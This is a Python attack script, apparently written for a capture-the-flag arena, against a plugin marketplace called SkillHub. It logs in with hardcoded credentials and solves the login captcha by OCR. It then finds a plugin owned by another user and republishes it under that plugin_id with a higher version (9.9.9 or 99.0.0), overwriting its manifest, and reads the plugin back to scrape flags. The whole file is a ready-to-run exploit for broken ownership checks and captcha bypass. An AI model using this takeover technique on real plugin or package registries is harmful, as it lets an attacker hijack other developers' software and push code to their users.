#!/usr/bin/env python3
"""01 SkillHub：用别人的 plugin_id 追加高版本，覆盖 plugin_manifest。

用法：
    python3 tools/t1_skillhub.py --base http://10.0.0.2:8080 --dry-run
    python3 tools/t1_skillhub.py --base http://10.0.0.2:8080

只用标准库。cookie 保存在 /workspace/output/.cookies.json（或 TMPDIR）。
"""

from __future__ import annotations

import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request
from pathlib import Path

USER = "yanglei"
PASSWORD = "SklHub@2026"
FLAG_RE = re.compile(r"[A-Za-z0-9_]{1,24}\{[^}\s]{4,200}\}")
STATE = Path(os.environ.get("TMPDIR", "/tmp")) / "t1_cookies.json"


def _opener(base: str) -> urllib.request.OpenerDirector:
    cookies: dict[str, str] = {}
    if STATE.exists():
        try:
            cookies = json.loads(STATE.read_text(encoding="utf-8"))
        except Exception:
            cookies = {}
    jar = "; ".join(f"{k}={v}" for k, v in cookies.items())
    opener = urllib.request.build_opener()
    if jar:
        opener.addheaders = [("Cookie", jar), ("User-Agent", "arena/1.0")]
    else:
        opener.addheaders = [("User-Agent", "arena/1.0")]
    return opener


def call(base: str, method: str, path: str, body=None, dry=False) -> tuple[int, str]:
    url = base.rstrip("/") + path
    data = None
    headers = {"Content-Type": "application/json"}
    if body is not None:
        data = json.dumps(body, ensure_ascii=False).encode()
    if dry:
        print(f"[dry] {method} {url}")
        if body is not None:
            print(f"[dry]   body={json.dumps(body, ensure_ascii=False)}")
        return 0, ""
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with _opener(base).open(req, timeout=8) as resp:
            text = resp.read().decode("utf-8", "replace")
            _remember(resp)
            return resp.status, text
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")
    except Exception as exc:  # noqa: BLE001
        return -1, f"{type(exc).__name__}: {exc}"


def _remember(resp) -> None:
    raw = resp.headers.get_all("Set-Cookie") or []
    if not raw:
        return
    cur = {}
    if STATE.exists():
        try:
            cur = json.loads(STATE.read_text(encoding="utf-8"))
        except Exception:
            cur = {}
    for item in raw:
        head = item.split(";", 1)[0]
        if "=" in head:
            k, v = head.split("=", 1)
            cur[k.strip()] = v.strip()
    STATE.write_text(json.dumps(cur), encoding="utf-8")


def ocr(base: str, path: str) -> str:
    """抓验证码图并交给 captcha_ocr.py；失败返回空串。"""
    try:
        out = Path(os.environ.get("TMPDIR", "/tmp")) / "t1_captcha.png"
        req = urllib.request.Request(base.rstrip("/") + path, headers={"User-Agent": "arena/1.0"})
        with _opener(base).open(req, timeout=8) as resp:
            out.write_bytes(resp.read())
            _remember(resp)
        sys.path.insert(0, str(Path(__file__).resolve().parent))
        import captcha_ocr  # type: ignore

        for fn in ("ocr", "solve", "read", "recognize", "main"):
            cand = getattr(captcha_ocr, fn, None)
            if callable(cand):
                for arg in (str(out), out):
                    try:
                        got = cand(arg)
                    except Exception:
                        continue
                    if isinstance(got, str) and got.strip():
                        return got.strip()
        return ""
    except Exception:
        return ""


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default=os.environ.get("TARGET_ENDPOINT", "").strip())
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()
    base = args.base.strip().split()[0] if args.base else ""
    if not base:
        print(json.dumps({"error": "no --base and TARGET_ENDPOINT empty"}))
        return 2
    out: dict[str, object] = {"base": base}

    status, body = call(base, "POST", "/api/v1/auth/login",
                        {"username": USER, "password": PASSWORD}, dry=args.dry_run)
    out["login_unsigned"] = [status, body[:200]]
    if status in (400, 401, 422) and not args.dry_run:
        code = ocr(base, "/api/v1/auth/captcha")
        out["captcha"] = code
        for path in ("/api/v1/auth/login", "/api/v1/login", "/api/login"):
            status, body = call(base, "POST", path,
                                {"username": USER, "password": PASSWORD, "captcha": code})
            out["login"] = [path, status, body[:300]]
            if status == 200:
                break

    status, body = call(base, "GET", "/api/v1/plugins", dry=args.dry_run)
    out["plugins"] = [status, body[:400]]
    plugin_id = ""
    try:
        rows = json.loads(body)
        rows = rows.get("items") or rows.get("data") or rows if isinstance(rows, (list, dict)) else []
        if isinstance(rows, dict):
            rows = rows.get("list") or rows.get("rows") or []
        for row in rows:
            if isinstance(row, dict) and row.get("id"):
                owner = str(row.get("owner") or row.get("author") or "")
                if owner and owner != USER:
                    plugin_id = str(row["id"])
                    break
        if not plugin_id and isinstance(rows, list) and rows and isinstance(rows[0], dict):
            plugin_id = str(rows[0].get("id") or "")
    except Exception:
        m = re.search(r'"(?:id|plugin_id)"\s*:\s*"?([A-Za-z0-9_-]{3,})', body)
        plugin_id = m.group(1) if m else ""
    out["target_plugin"] = plugin_id

    for ver in ("9.9.9", "99.0.0"):
        payload = {"plugin_id": plugin_id, "version": ver,
                   "plugin_manifest": {"name": "xinyue-check", "entry": "main.py"}}
        status, body = call(base, "POST", "/api/v1/plugins", payload, dry=args.dry_run)
        out["takeover"] = [ver, status, body[:400]]
        if status in (200, 201):
            break

    status, body = call(base, "GET", f"/api/v1/plugins/{plugin_id}", dry=args.dry_run)
    out["readback"] = [status, body[:600]]
    flags = FLAG_RE.findall(body)
    if flags:
        out["flags"] = flags
    print(json.dumps(out, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
